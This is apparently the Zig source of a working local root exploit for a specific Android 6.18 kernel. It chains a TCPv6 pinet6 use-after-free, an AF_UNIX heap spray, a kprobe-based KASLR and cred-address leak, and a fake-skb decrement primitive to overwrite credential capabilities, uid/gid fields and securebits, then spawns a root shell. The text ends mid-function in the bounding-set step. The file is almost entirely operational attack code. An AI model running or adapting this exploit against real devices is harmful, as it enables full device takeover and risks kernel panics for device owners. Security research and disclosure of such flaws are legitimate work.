//! CVE-2026-143466 local privilege escalation for
//! 6.18.21-android17-5-gc3cd730ba182-abogki587179908-4k (Zig 0.17.1, no libc).
//!
//! Chain:
//!   1. tracefs kprobes (u6 / pcr / pco / sr), raw trace_pipe_raw oracle
//!   2. fork once -> cred pointer from the prepare_creds kretprobe
//!   3. build N triggers (AF_INET6 listener -> IPV6_ADDRFORM -> connect(AF_UNSPEC)
//!      -> IPv4 listener -> 64 accepted children sharing the parent's pinet6)
//!   4. close all parents; their tcp6_sock slab pages go back to the buddy
//!   5. spray 24 AF_UNIX DGRAM pairs with 48768-byte payloads (16000-byte
//!      linear head + 32 KiB order-3 frag page, same order as TCPv6 slab)
//!   6. close one child per trigger; the u6 probe reports np (dangling
//!      pinet6) and the pinfo+0x68 marker when np lands in a sprayed page.
//!      That same record gives the KASLR slide (`ip` - link addr).
//!   7. use the remaining children of the hit trigger as a pool: each close
//!      runs inet6_cleanup_sock -> sk_skb_reason_drop(fake skb) -> __kfree_skb
//!      -> sock_rfree -> __sk_mem_reduce_allocated, which does
//!      `*(u32*)(target - pcoff + per_cpu_offset[cpu]) -= pages`.
//!      The fake skb uses head=0, fclone=1, fclone-refcount=2 so the whole
//!      path is fault-free under panic_on_oops=1.
//!   8. write cap_permitted/cap_effective words -> 0xffffffff and zero the
//!      uid/gid fields, then fork/exec /system/bin/sh as proof.
//!   9. never exit: dangling pinet6 pointers stay referenced by open fds.

const std = @import("std");
const sys = @import("sys.zig");
const log = @import("log.zig");
const util = @import("util.zig");
const target = @import("target.zig");
const trace = @import("trace.zig");
const skb = @import("skb.zig");
const uds = @import("uds.zig");
const trigger = @import("trigger.zig");
const status = @import("status.zig");
const ksu = @import("ksu.zig");

const MAX_TRIG: usize = 300;
const BASE_PORT: u16 = 20000;
const KSU_KO: [*:0]const u8 = "/data/local/tmp/ksu.ko";

var g_trigs: [MAX_TRIG]trigger.Trig = @splat(.{});
var g_trig_np: [MAX_TRIG]u64 = @splat(0); // parent pinfo ptr per trigger (from u6 at ADDRFORM)
var g_uds: uds.Uds = .{};
var g_payload: [target.DGRAM_LEN]u8 = undefined;
var g_det_payload: [target.DGRAM_LEN]u8 = undefined;
var g_drain: trace.Drain = undefined;

// write-stage context
var g_base: u64 = 0;
var g_slide: u64 = 0;
var g_pcoff: u64 = 0;
var g_cpu: u32 = 0;
var g_body_cpu: u32 = 0;
var g_securebits: u64 = 0;
var g_pool: [trigger.NCH]sys.fd_t = @splat(0);
var g_pool_n: usize = 0;

fn findTrigByNp(np: u64, made: usize) ?usize {
    var i: usize = 0;
    while (i < made) : (i += 1) {
        if (g_trig_np[i] == np) return i;
    }
    return null;
}

/// Initial detect spray spread over every allowed CPU so order-3 frag pages
/// pop the per-CPU PCP order-3 lists on each core (RCU callbacks freeing the
/// TCPv6 slabs run on unbound rcuo threads and may have freed them anywhere).
fn sprayDetectAllCpus(payload: *const [target.DGRAM_LEN]u8, aff: u64) !u32 {
    var ncpu: usize = 0;
    var c: u32 = 0;
    while (c < trace.CPU_MAX) : (c += 1) {
        if ((aff & (@as(u64, 1) << @intCast(c))) != 0) ncpu += 1;
    }
    if (ncpu == 0) return error.NoCpu;
    var total: u32 = 0;
    var idx: usize = 0;
    c = 0;
    while (c < trace.CPU_MAX) : (c += 1) {
        if ((aff & (@as(u64, 1) << @intCast(c))) == 0) continue;
        const from = idx * g_uds.used / ncpu;
        const to = (idx + 1) * g_uds.used / ncpu;
        idx += 1;
        if (from >= to) continue;
        sys.schedSetAffinity(0, c) catch continue;
        const n = try g_uds.sprayRange(payload, from, to);
        total += n;
    }
    sys.schedSetAffinity(0, g_body_cpu) catch {};
    return total;
}

fn holdOk(reason: []const u8) noreturn {
    log.event("kind=result status=ok reason={s}", .{reason});
    hold(reason);
}

fn holdFail(reason: []const u8) noreturn {
    log.event("kind=result status=fail reason={s}", .{reason});
    hold(reason);
}

fn hold(reason: []const u8) noreturn {
    ignoreStopSignals();
    log.print("[QUARANTINE] reason={s}\n", .{reason});
    log.print("[QUARANTINE] holding dangling socket fds; DO NOT kill this process, reboot the device to clean up.\n", .{});
    _ = util.writeFile("/proc/self/oom_score_adj", "-1000") catch {};
    // Tear down tracefs before parking: stop tracing, disable/remove all four
    // kprobes and shrink the ring buffer.  Otherwise getuid/prepare_creds/
    // sock_rfree kprobes keep firing and filling the ring forever.
    trace.cleanup();
    // Park in an untimed futex wait: no periodic timer wakeups.
    var park: u32 = 0;
    while (true) {
        sys.futexWait(&park, 0, -1) catch {};
    }
}

fn die(reason: []const u8) noreturn {
    log.print("[-] {s}\n", .{reason});
    log.event("kind=result status=fail reason={s}", .{reason});
    trace.cleanup();
    log.event("kind=exit code=1", .{});
    sys.exitGroup(1);
}

fn dieErr(what: []const u8, e: anyerror) noreturn {
    log.print("[-] {s}: {s}\n", .{ what, @errorName(e) });
    log.event("kind=result status=fail reason={s}: {s}", .{ what, @errorName(e) });
    trace.cleanup();
    log.event("kind=exit code=1", .{});
    sys.exitGroup(1);
}

/// Make accidental Ctrl-C / adb disconnect / `kill <pid>` harmless.  After the
/// hazard point, exiting would close fds that reference dangling pinet6
/// pointers and can panic the kernel; only reboot resets the device.
fn ignoreStopSignals() void {
    sys.ignoreSigpipe() catch {};
    sys.ignoreSignal(sys.SIG.INT) catch {};
    sys.ignoreSignal(sys.SIG.QUIT) catch {};
    sys.ignoreSignal(sys.SIG.HUP) catch {};
    sys.ignoreSignal(sys.SIG.TERM) catch {};
}

// ---------------------------------------------------------------------------
// trace helpers
// ---------------------------------------------------------------------------

fn waitCred(tid_to_match: sys.fd_t) !u64 {
    var tries: usize = 0;
    while (tries < 200) : (tries += 1) {
        trace.drain(&g_drain);
        for (g_drain.pcr[0..g_drain.pcr_n]) |r| {
            if (r.pid == tid_to_match and r.ret != 0 and (r.ret >> 40) == 0xffffff) return r.ret;
        }
        try sys.sleepMs(5);
    }
    return error.CredNotObserved;
}

fn readPco(out: *[4]u64) !void {
    var tries: usize = 0;
    while (tries < 20) : (tries += 1) {
        const tid = sys.gettid();
        _ = sys.getuid();
        trace.drain(&g_drain);
        for (g_drain.pco[0..g_drain.pco_n]) |r| {
            if (r.pid == tid and (r.o[0] != 0 or r.o[1] != 0 or r.o[2] != 0 or r.o[3] != 0)) {
                out.* = r.o;
                return;
            }
        }
        try sys.sleepMs(5);
    }
    return error.PcoNotObserved;
}

/// Close a plain AF_INET6 TCP socket and check that the u6 probe yields an
/// aligned slide.  Runs before any hazardous step, so failure is exit-safe.
fn selftest() !void {
    trace.drain(&g_drain);
    const fd = try sys.socket(sys.AF.INET6, sys.SOCK.STREAM | sys.SOCK.CLOEXEC, 0);
    sys.closeFd(fd);
    var tries: usize = 0;
    while (tries < 150) : (tries += 1) {
        trace.rearm();
        trace.drain(&g_drain);
        for (g_drain.u6[0..g_drain.u6_n]) |r| {
            if (r.ip >= target.LINK_INET6_CLEANUP_SOCK) {
                const s = r.ip - target.LINK_INET6_CLEANUP_SOCK;
                if ((s & (target.SLIDE_ALIGN - 1)) == 0 and s < target.SLIDE_MAX) {
                    log.print("[*] trace selftest ok: slide={x} cpu={d} np={x}\n", .{ s, r.cpu, r.np });
                    return;
                }
                log.print("[!] trace selftest bad ip={x} (slide={x})\n", .{ r.ip, s });
            }
        }
        try sys.sleepMs(2);
    }
    return error.SelftestTimeout;
}

// ---------------------------------------------------------------------------
// write primitive
// ---------------------------------------------------------------------------

/// Run one pool trigger for `addr -= amt`.
/// Errors:
///   * `error.NoFire`  - no sock_rfree record observed; safe to retry;
///   * anything else   - invalid spec, empty pool, or a recorded `sr` whose
///                       truesize/cpu disagrees (fatal: do NOT retry).
fn writeOnce(addr: u64, amt: u32) !void {
    if (g_pool_n == 0) return error.EmptyPool;
    if (g_base == 0 or g_slide == 0 or g_pcoff == 0) return error.NotReady;
    const spec = skb.WriteSpec{
        .page_base = g_base,
        .slide = g_slide,
        .pcoff = g_pcoff,
        .addr = addr,
        .amt = amt,
    };
    try skb.buildWritePayload(&g_payload, spec);
    _ = try g_uds.spray(&g_payload);
    trace.drain(&g_drain); // drop stale records before the close

    g_pool_n -= 1;
    const fd = g_pool[g_pool_n];
    sys.closeFd(fd);

    const fake = g_base + target.FAKE_SKB_OFF;
    const want_ts: u32 = amt << 12;
    // The destructor normally runs synchronously or in the loopback softirq
    // right after close(); wait up to ~200 ms (still on the pinned CPU, so
    // TPIDR_EL1 remains __per_cpu_offset[cpu]).
    var tries: usize = 0;
    while (tries < 200) : (tries += 1) {
        trace.drain(&g_drain);
        for (g_drain.sr[0..g_drain.sr_n]) |r| {
            if (r.skb == fake) {
                if (r.ts != want_ts) {
                    log.print("[!] sr truesize={x} expected={x}\n", .{ r.ts, want_ts });
                    return error.TruesizeMismatch;
                }
                if (r.cpu != g_cpu) {
                    log.print("[!] sr ran on cpu={d}, pinned to {d}\n", .{ r.cpu, g_cpu });
                    return error.CpuMismatch;
                }
                // Let the rest of __kfree_skb (fclone refcount write at
                // +0x1f0) finish in the softirq before we drain/re-spray the
                // datagram page again.
                sys.sleepMs(2) catch {};
                return;
            }
        }
        try sys.sleepMs(1);
    }
    return error.NoFire;
}

fn writeVerified(addr: u64, amt: u32) !void {
    var round: usize = 0;
    while (round < 3) : (round += 1) {
        writeOnce(addr, amt) catch |e| {
            if (e != error.NoFire) return e;
            log.print("[!] no sock_rfree hit (addr={x} amt={d}), attempt {d}/3\n", .{ addr, amt, round + 1 });
            continue;
        };
        return;
    }
    return error.NoFire;
}

// ---------------------------------------------------------------------------
// rootproof shell
// ---------------------------------------------------------------------------

fn readEnforce() !u32 {
    var buf: [32]u8 = undefined;
    const n = try util.readFile("/sys/fs/selinux/enforce", &buf);
    const v = util.parseU64(buf[0..n]) orelse return error.BadValue;
    if (v > 0xffffffff) return error.BadValue;
    return @intCast(v);
}

/// Decrement the 32-bit word at `addr` until it becomes 0xffffffff, splitting
/// into <= 0x7ffff-page steps (truesize must stay below 2^31).
fn subtractToAllOnes(addr: u64, old: u32) !void {
    var rem: u64 = @as(u64, old) + 1;
    if (rem == (@as(u64, 1) << 32)) return; // already 0xffffffff
    while (rem > 0) {
        const step: u32 = @intCast(@min(rem, @as(u64, 0x7ffff)));
        try writeVerified(addr, step);
        rem -= step;
    }
}

fn runShellProof() void {
    const pipe = sys.pipe2(sys.O.CLOEXEC) catch |e| {
        log.print("[!] shell proof pipe failed: {s}\n", .{@errorName(e)});
        return;
    };
    const pid = sys.fork() catch |e| {
        log.print("[!] shell proof fork failed: {s}\n", .{@errorName(e)});
        sys.closeFd(pipe.a);
        sys.closeFd(pipe.b);
        return;
    };
    if (pid == 0) {
        _ = sys.dup2(pipe.b, 1) catch {};
        _ = sys.dup2(pipe.b, 2) catch {};
        sys.closeFd(pipe.a);
        sys.closeFd(pipe.b);
        const cmd = "id; grep -E '^(Uid|Gid|CapPrm|CapEff|CapBnd|CapAmb):' /proc/self/status || true; echo selinux=$(cat /sys/fs/selinux/enforce 2>/dev/null)";
        var argv = [_:null]?[*:0]const u8{ "/system/bin/sh", "-c", cmd };
        var envp = [_:null]?[*:0]const u8{"PATH=/system/bin:/system/xbin"};
        sys.execve("/system/bin/sh", @ptrCast(&argv), @ptrCast(&envp)) catch {};
        sys.exitGroup(127);
    }
    sys.closeFd(pipe.b);
    var out: [2048]u8 = undefined;
    var used: usize = 0;
    while (used < out.len) {
        const n = sys.read(pipe.a, out[used..]) catch break;
        if (n == 0) break;
        used += n;
    }
    sys.closeFd(pipe.a);
    var wst: i32 = 0;
    _ = sys.wait4(pid, &wst, 0) catch {};
    if (used > 0) {
        log.print("[WIN] child shell output:\n{s}\n", .{out[0..used]});
    } else {
        log.print("[!] child shell produced no output (wait status={d})\n", .{wst});
    }
}

/// True when argv[1] equals `word` (from /proc/self/cmdline, no libc).
fn argIs(word: []const u8) bool {
    var b: [512]u8 = undefined;
    const n = util.readFile("/proc/self/cmdline", &b) catch return false;
    if (n == 0) return false;
    var i: usize = 0;
    while (i < n and b[i] != 0) i += 1; // argv[0]
    while (i < n and b[i] == 0) i += 1;
    if (i >= n) return false;
    var j = i;
    while (j < n and b[j] != 0) j += 1;
    return std.mem.eql(u8, b[i..j], word);
}

/// Exit code of a wait4 status: normal exit code, or 1 if killed by signal.
fn waitExitCode(wst: i32) u8 {
    if ((wst & 0x7f) != 0) return 1;
    return @intCast((wst >> 8) & 0xff);
}

/// Non-destructive pre-flight: probe tracefs, slide, pco and prepare_creds
/// without touching any socket.  Exits cleanly, so it is always safe to run.
fn runCheck() noreturn {
    trace.setup() catch |e| dieErr("tracefs setup failed", e);
    selftest() catch |e| dieErr("trace kprobe selftest failed (u6 probe)", e);
    var pco: [4]u64 = @splat(0);
    readPco(&pco) catch |e| dieErr("pco probe failed (__per_cpu_offset)", e);
    log.print("[*] per_cpu_offset: {x} {x} {x} {x}\n", .{ pco[0], pco[1], pco[2], pco[3] });
    const fork_tid = sys.gettid();
    const pid = sys.fork() catch |e| dieErr("fork failed", e);
    if (pid > 0) {
        var wst: i32 = 0;
        _ = sys.wait4(pid, &wst, 0) catch {
            log.event("kind=result status=fail reason=parent_wait_failed", .{});
            log.event("kind=exit code=1", .{});
            sys.exitGroup(1);
        };
        trace.cleanup();
        sys.exitGroup(waitExitCode(wst));
    }
    const cred = waitCred(fork_tid) catch |e| dieErr("prepare_creds probe did not yield a cred pointer", e);
    log.print("[*] CHECK_OK cred={x}\n", .{cred});
    log.event("kind=result status=ok reason=check", .{});
    trace.cleanup();
    log.event("kind=exit code=0", .{});
    sys.exitGroup(0);
}

// ---------------------------------------------------------------------------
// main
// ---------------------------------------------------------------------------

pub fn main() void {
    ignoreStopSignals();
    const is_check = argIs("check");
    log.event("kind=start profile=143466 mode={s}", .{if (is_check) "check" else "full"});
    log.print("[*] o3pe x466 start uid={d} euid={d} gid={d} tid={d} pid={d}\n", .{
        sys.getuid(), sys.geteuid(), sys.getgid(), sys.gettid(), sys.getpid(),
    });
    {
        // PR_GET_SECUREBITS=27, PR_GET_NO_NEW_PRIVS=39 (diagnostic + clear target)
        const sb = sys.prctl(27, 0, 0, 0, 0) catch 0xffffffff;
        const nnp = sys.prctl(39, 0, 0, 0, 0) catch 0xffffffff;
        g_securebits = sb;
        log.print("[i] securebits={d} no_new_privs={d}\n", .{ sb, nnp });
    }
    var tmp: [512]u8 = undefined;
    {
        if (util.readFile("/proc/sys/kernel/panic_on_oops", &tmp)) |n| {
            if (n > 0) log.print("[*] panic_on_oops={s}", .{std.mem.trim(u8, tmp[0..n], " \r\n")});
        } else |e| log.print("[!] read panic_on_oops failed: {s}\n", .{@errorName(e)});
        if (util.readFile("/proc/cmdline", &tmp)) |m| {
            if (m > 0) log.print("\n[*] cmdline={s}", .{std.mem.trim(u8, tmp[0..m], " \r\n")});
        } else |e| log.print("\n[!] read cmdline failed: {s}\n", .{@errorName(e)});
        log.print("\n", .{});
    }

    // Capture the full allowed CPU mask before pinning: sprayDetectAllCpus()
    // needs every allowed CPU, while the probe selftest must stay on one of
    // the CPUs whose raw trace buffer `trace.drain` actually reads (0..3).
    const allowed_aff = sys.schedGetAffinity(0) catch 0;
    log.print("[i] affinity mask={x}\n", .{allowed_aff});
    {
        var pc: u32 = 0;
        while (pc < 4) : (pc += 1) {
            if ((allowed_aff & (@as(u64, 1) << @intCast(pc))) != 0) {
                sys.schedSetAffinity(0, pc) catch |e| {
                    log.print("[!] sched_setaffinity({d}) failed: {s}\n", .{ pc, @errorName(e) });
                };
                log.print("[i] pinned for selftest cpu={d}\n", .{pc});
                break;
            }
        }
    }

    if (is_check) runCheck();

    // ---- 1. tracefs ----
    trace.setup() catch |e| dieErr("tracefs setup failed", e);
    selftest() catch |e| dieErr("trace kprobe selftest failed (u6 probe)", e);

    // ---- 2. own cred via fork + prepare_creds kretprobe ----
    const fork_tid = sys.gettid();
    const pid = sys.fork() catch |e| dieErr("fork failed", e);
    if (pid > 0) {
        // The forked child owns the freshly prepared cred captured by `pcr`
        // and is the long-lived hazard process.  Keep the parent parked in
        // wait4 so adb shell / `tee` stays attached to the child's stderr
        // instead of closing the pipe as soon as the parent exits.
        var wst: i32 = 0;
        _ = sys.wait4(pid, &wst, 0) catch {
            log.event("kind=result status=fail reason=parent_wait_failed", .{});
            log.event("kind=exit code=1", .{});
            sys.exitGroup(1);
        };
        sys.exitGroup(waitExitCode(wst));
    }
    const cred = waitCred(fork_tid) catch |e| dieErr("prepare_creds probe did not yield a cred pointer", e);
    log.print("[*] cred={x}\n", .{cred});

    // ---- 3. per-cpu offsets and CPU pinning ----
    var pco: [4]u64 = @splat(0);
    readPco(&pco) catch |e| dieErr("pco probe failed (__per_cpu_offset)", e);
    log.print("[*] per_cpu_offset: {x} {x} {x} {x}\n", .{ pco[0], pco[1], pco[2], pco[3] });

    // Use the pre-pin mask (sched_getaffinity now reports only CPU0).
    const aff = allowed_aff;
    var cpu: u32 = 0;
    while (cpu < 4) : (cpu += 1) {
        if ((aff & (@as(u64, 1) << @intCast(cpu))) != 0 and pco[cpu] != 0) break;
    }
    if (cpu >= 4) die("no usable CPU (affinity/pco)");
    sys.schedSetAffinity(0, cpu) catch |e| dieErr("sched_setaffinity failed", e);
    {
        const after = sys.schedGetAffinity(0) catch |e| dieErr("sched_getaffinity verify failed", e);
        if ((after & (@as(u64, 1) << @intCast(cpu))) == 0) die("cpu affinity did not stick");
    }
    log.print("[*] pinned to cpu={d} pcoff={x}\n", .{ cpu, pco[cpu] });
    g_body_cpu = cpu;

    // ---- 4. rlimit + triggers ----
    var nofile_cur: u64 = 1024;
    var nofile_max: u64 = 1024;
    if (sys.getrlimit(sys.RLIMIT_NOFILE)) |rl| {
        nofile_cur = rl.cur;
        nofile_max = rl.max;
        if (rl.cur < 16384 and rl.max > rl.cur) {
            const want = @min(rl.max, @as(u64, 20000));
            if (sys.setrlimit(sys.RLIMIT_NOFILE, .{ .cur = want, .max = rl.max })) |_| {
                nofile_cur = want;
            } else |e| log.print("[!] setrlimit(NOFILE) failed: {s}\n", .{@errorName(e)});
        }
    } else |e| log.print("[!] getrlimit(NOFILE) failed: {s}\n", .{@errorName(e)});
    log.print("[*] RLIMIT_NOFILE cur={d} max={d}\n", .{ nofile_cur, nofile_max });

    var max_trig: usize = MAX_TRIG;
    if (nofile_cur > 256) {
        const budget = (nofile_cur - 256) / (trigger.NCH + 1);
        if (budget < max_trig) max_trig = @intCast(budget);
    } else {
        max_trig = 0;
    }
    if (max_trig < 8) die("RLIMIT_NOFILE too low for triggers");

    var made: usize = 0;
    const my_tid = sys.gettid();
    var np_captured: usize = 0;
    while (made < max_trig) : (made += 1) {
        const port: u16 = BASE_PORT + @as(u16, @intCast(made));
        trace.rearm();
        trigger.makeTrigger(port, &g_trigs[made]) catch |e| {
            log.print("[!] makeTrigger failed at {d}: {s}\n", .{ made, @errorName(e) });
            break;
        };
        // IPV6_ADDRFORM calls inet6_cleanup_sock synchronously; its u6 record
        // carries the parent's pinfo pointer (np), unique per trigger.
        trace.drain(&g_drain);
        var ji: usize = 0;
        while (ji < g_drain.u6_n) : (ji += 1) {
            const r = g_drain.u6[ji];
            if (r.pid == my_tid and skb.slotOf(r.np) != null) {
                g_trig_np[made] = r.np;
                np_captured += 1;
            }
        }
        if ((made & 15) == 15) log.print("[*] triggers made={d}/{d} np={d}\n", .{ made + 1, max_trig, np_captured });
    }
    log.print("[*] triggers={d} np_captured={d}\n", .{ made, np_captured });
    if (made < 8) {
        var i: usize = 0;
        while (i < made) : (i += 1) trigger.closeAll(&g_trigs[i]);
        die("too few triggers created");
    }

    // ---- 5. hazard begins: close every parent ----
    log.print("[*] closing {d} parents (hazard begins)\n", .{made});
    {
        var i: usize = 0;
        while (i < made) : (i += 1) {
            if (g_trigs[i].parent) |fd| {
                sys.closeFd(fd);
                g_trigs[i].parent = null;
            }
        }
    }
    sys.sleepMs(1500) catch {};
    trace.rearm();

    // ---- 6. spray detection payload (every CPU's PCP order-3 list) ----
    g_uds.init() catch |e| {
        log.print("[!] uds init failed: {s}\n", .{@errorName(e)});
        holdFail("uds init failed");
    };
    skb.buildDetectPayload(&g_det_payload) catch |e| {
        log.print("[!] buildDetectPayload failed: {s}\n", .{@errorName(e)});
        holdFail("buildDetectPayload failed");
    };
    if (g_uds.used == 0) holdFail("detect spray failed (no uds pairs)");
    const det_sent = sprayDetectAllCpus(&g_det_payload, aff) catch |e| {
        log.print("[!] detect spray failed: {s}\n", .{@errorName(e)});
        holdFail("detect spray failed");
    };
    log.print("[*] detect spray datagrams={d}\n", .{det_sent});

    // ---- 7. probe triggers one by one ----
    var hit_i: usize = 0;
    var hit_rec: trace.U6Rec = undefined;
    var hit = false;
    {
        var i: usize = 0;
        while (i < made and !hit) : (i += 1) {
            const fd = g_trigs[i].child[0] orelse continue;
            g_trigs[i].child[0] = null;
            trace.drain(&g_drain);
            trace.rearm();
            sys.closeFd(fd);
            var t: usize = 0;
            while (t < 50 and !hit) : (t += 1) {
                trace.drain(&g_drain);
                for (g_drain.u6[0..g_drain.u6_n]) |r| {
                    if (r.mk == target.MARK_MAGIC) {
                        hit = true;
                        hit_rec = r;
                        hit_i = findTrigByNp(r.np, made) orelse i;
                        break;
                    }
                }
                if (!hit) {
                    if ((t % 10) == 9) trace.rearm();
                    sys.sleepMs(1) catch {};
                }
            }
            if (!hit and (i & 31) == 31) log.print("[*] probed {d}/{d} triggers\n", .{ i + 1, made });
        }
    }
    if (!hit) {
        // Give delayed asynchronous cleanup (kworker/softirq) a final window.
        var t: usize = 0;
        while (t < 500 and !hit) : (t += 1) {
            trace.drain(&g_drain);
            for (g_drain.u6[0..g_drain.u6_n]) |r| {
                if (r.mk == target.MARK_MAGIC) {
                    hit = true;
                    hit_rec = r;
                    hit_i = findTrigByNp(r.np, made) orelse 0;
                    break;
                }
            }
            if (!hit) {
                if ((t % 50) == 49) trace.rearm();
                sys.sleepMs(1) catch {};
            }
        }
    }
    if (!hit) holdFail("no marker hit");

    // ---- 8. validate oracle / compute slide + page base ----
    if (hit_rec.ip < target.LINK_INET6_CLEANUP_SOCK) holdFail("u6 ip below link base");
    const slide = hit_rec.ip - target.LINK_INET6_CLEANUP_SOCK;
    if ((slide & (target.SLIDE_ALIGN - 1)) != 0 or slide >= target.SLIDE_MAX) {
        log.print("[!] bad slide={x} ip={x}\n", .{ slide, hit_rec.ip });
        holdFail("bad slide");
    }
    const slot = skb.slotOf(hit_rec.np) orelse {
        log.print("[!] np={x} does not match 0xa00/0x980 geometry\n", .{hit_rec.np});
        holdFail("np geometry mismatch");
    };
    if (hit_rec.cpu >= 4) holdFail("u6 record cpu out of range");
    if (hit_rec.cpu != cpu) {
        log.print("[!] u6 record cpu={d}, pinned cpu={d} (adapting)\n", .{ hit_rec.cpu, cpu });
        if (pco[hit_rec.cpu] == 0) holdFail("no pcoff for u6 cpu");
        cpu = hit_rec.cpu;
        sys.schedSetAffinity(0, cpu) catch {};
    }
    g_base = hit_rec.np & target.PAGE_BASE_MASK;
    g_slide = slide;
    g_cpu = cpu;
    g_pcoff = pco[cpu];
    log.print("[ORACLE] hit_i={d} slot={d} cpu={d} slide={x} np={x} B={x} pcoff={x}\n", .{
        hit_i, slot, g_cpu, g_slide, hit_rec.np, g_base, g_pcoff,
    });

    // ---- 9. pool = remaining children of the hit trigger ----
    {
        var k: usize = 1;
        while (k < trigger.NCH) : (k += 1) {
            if (g_trigs[hit_i].child[k]) |fd| {
                g_pool[g_pool_n] = fd;
                g_trigs[hit_i].child[k] = null;
                g_pool_n += 1;
            }
        }
    }
    log.print("[*] pool={d}\n", .{g_pool_n});
    if (g_pool_n < 16) holdFail("pool too small");

    log.event("kind=phase name=oracle slide={x}", .{g_slide});
    log.event("kind=phase name=write", .{});
    // ---- 10. caps ----
    var st = status.read() catch |e| {
        log.print("[!] read /proc/self/status failed: {s}\n", .{@errorName(e)});
        holdFail("read /proc/self/status failed");
    };
    log.print("[*] before: uid={d} euid={d} gid={d} CapPrm={x} CapEff={x}\n", .{
        st.uid[0], st.uid[1], st.gid[0], st.cap_prm, st.cap_eff,
    });

    const CapWord = struct { off: u64, old: u32, which: u8 };
    const cap_words = [_]CapWord{
        .{ .off = target.CRED_CAP_PERMITTED, .old = @truncate(st.cap_prm), .which = 0 },
        .{ .off = target.CRED_CAP_PERMITTED + 4, .old = @truncate(st.cap_prm >> 32), .which = 1 },
        .{ .off = target.CRED_CAP_EFFECTIVE, .old = @truncate(st.cap_eff), .which = 2 },
        .{ .off = target.CRED_CAP_EFFECTIVE + 4, .old = @truncate(st.cap_eff >> 32), .which = 3 },
    };
    for (cap_words) |w| {
        if (w.old == 0xffffffff) continue;
        const amt: u32 = w.old +% 1; // new = old - (old+1) = 0xffffffff
        if (amt == 0 or amt > 0x7ffff) holdFail("cap amount out of range");
        writeVerified(cred + w.off, amt) catch |e| {
            log.print("[!] cap write off={x} failed: {s}\n", .{ w.off, @errorName(e) });
            holdFail("cap write failed");
        };
        const st2 = status.read() catch |e| {
            log.print("[!] read status after cap write failed: {s}\n", .{@errorName(e)});
            holdFail("read status after cap write failed");
        };
        const ok = switch (w.which) {
            0 => @as(u32, @truncate(st2.cap_prm)) == 0xffffffff,
            1 => @as(u32, @truncate(st2.cap_prm >> 32)) == 0xffffffff,
            2 => @as(u32, @truncate(st2.cap_eff)) == 0xffffffff,
            else => @as(u32, @truncate(st2.cap_eff >> 32)) == 0xffffffff,
        };
        if (!ok) {
            log.print("[!] cap word off={x} did not take effect (CapPrm={x} CapEff={x})\n", .{ w.off, st2.cap_prm, st2.cap_eff });
            holdFail("cap write verification failed");
        }
    }
    st = status.read() catch |e| {
        log.print("[!] read status after caps failed: {s}\n", .{@errorName(e)});
        holdFail("read status failed (caps)");
    };
    log.print("[*] after caps: CapPrm={x} CapEff={x} pool={d}\n", .{ st.cap_prm, st.cap_eff, g_pool_n });
    if (st.cap_prm != 0xffffffffffffffff or st.cap_eff != 0xffffffffffffffff) holdFail("caps not fully set");

    // ---- 11. uid / gid fields -> 0 ----
    const IdWord = struct { off: u64, old: u32, name: []const u8, sel: u8, is_gid: bool };
    const id_words = [_]IdWord{
        .{ .off = target.CRED_UID, .old = st.uid[0], .name = "uid", .sel = 0, .is_gid = false },
        .{ .off = target.CRED_EUID, .old = st.uid[1], .name = "euid", .sel = 1, .is_gid = false },
        .{ .off = target.CRED_SUID, .old = st.uid[2], .name = "suid", .sel = 2, .is_gid = false },
        .{ .off = target.CRED_FSUID, .old = st.uid[3], .name = "fsuid", .sel = 3, .is_gid = false },
        .{ .off = target.CRED_GID, .old = st.gid[0], .name = "gid", .sel = 0, .is_gid = true },
        .{ .off = target.CRED_EGID, .old = st.gid[1], .name = "egid", .sel = 1, .is_gid = true },
        .{ .off = target.CRED_SGID, .old = st.gid[2], .name = "sgid", .sel = 2, .is_gid = true },
        .{ .off = target.CRED_FSGID, .old = st.gid[3], .name = "fsgid", .sel = 3, .is_gid = true },
    };
    for (id_words) |w| {
        if (w.old == 0) continue;
        if (w.old > 0x7ffff) holdFail("id amount out of range");
        writeVerified(cred + w.off, w.old) catch |e| {
            log.print("[!] id write {s} off={x} failed: {s}\n", .{ w.name, w.off, @errorName(e) });
            holdFail("id write failed");
        };
        const st2 = status.read() catch |e| {
            log.print("[!] read status after id write failed: {s}\n", .{@errorName(e)});
            holdFail("read status after id write failed");
        };
        const now: u32 = if (!w.is_gid) st2.uid[w.sel] else st2.gid[w.sel];
        if (now != 0) {
            log.print("[!] id field {s} did not become 0 (now={d})\n", .{ w.name, now });
            holdFail("id write verification failed");
        }
    }

    st = status.read() catch |e| {
        log.print("[!] read status (final) failed: {s}\n", .{@errorName(e)});
        holdFail("read status failed (final)");
    };
    log.print("[*] final: uid={d} euid={d} gid={d} egid={d} CapPrm={x} CapEff={x} pool_left={d}\n", .{
        sys.getuid(), sys.geteuid(), sys.getgid(), sys.getegid(), st.cap_prm, st.cap_eff, g_pool_n,
    });
    if (sys.getuid() != 0 or sys.geteuid() != 0 or sys.getgid() != 0 or sys.getegid() != 0 or
        (st.cap_eff & status.CAP_FULL_MASK) != status.CAP_FULL_MASK or
        (st.cap_prm & status.CAP_FULL_MASK) != status.CAP_FULL_MASK)
    {
        holdFail("rootproof status mismatch");
    }
    log.print("[ROOTPROOF] uid=0 euid=0 gid=0 egid=0 CapEff={x}\n", .{st.cap_eff});

    // ---- 11.5 securebits -> 0 (allow uid 0 exec to gain root caps) ----
    if (g_securebits != 0) {
        if (g_securebits > 0x7ffff) {
            log.print("[!] securebits={d} too large for single decrement\n", .{g_securebits});
        } else {
            writeVerified(cred + target.CRED_SECUREBITS, @intCast(g_securebits)) catch |e| {
                log.print("[!] securebits write failed: {s}\n", .{@errorName(e)});
            };
            const sb2 = sys.prctl(27, 0, 0, 0, 0) catch 0xffffffff;
            log.print("[+] SECUREBITS clear: {d}->{d} pool_left={d}\n", .{ g_securebits, sb2, g_pool_n });
        }
    }

    // ---- 11.6 cap_bset (bounding set) -> all ones so exec keeps full caps ----
    {
        const stb = status.read() catch |e| {
            log.print("[!] read status (bset) failed: {s}\n", .{@errorName(e)});
            holdFail("read status failed (bset)");
        };
        if (stb.cap_bnd != 0xffffffffffffffff) {
            subtractToAllOnes(cred + target.CRED_CAP_BSET, @truncate(stb.cap_bnd)) catch |e| {
                log.print("[!] bset low write failed: {s}\n", .{@errorName(e)});
            };
            subtractToAllOnes(cred + target.CRED_CAP_BSET + 4, @truncate(stb.cap_bnd >> 32)) catch |e| {
                log.print("[!] bset high write failed: {s}\n", .{@errorName(e)});
            };
            const stb2 = status.read() catch |e| {
                log.print("[!] read status (bset result) failed: {s}\n", .{@errorName(e)});
                holdFail("read status failed (bset result)");
            };
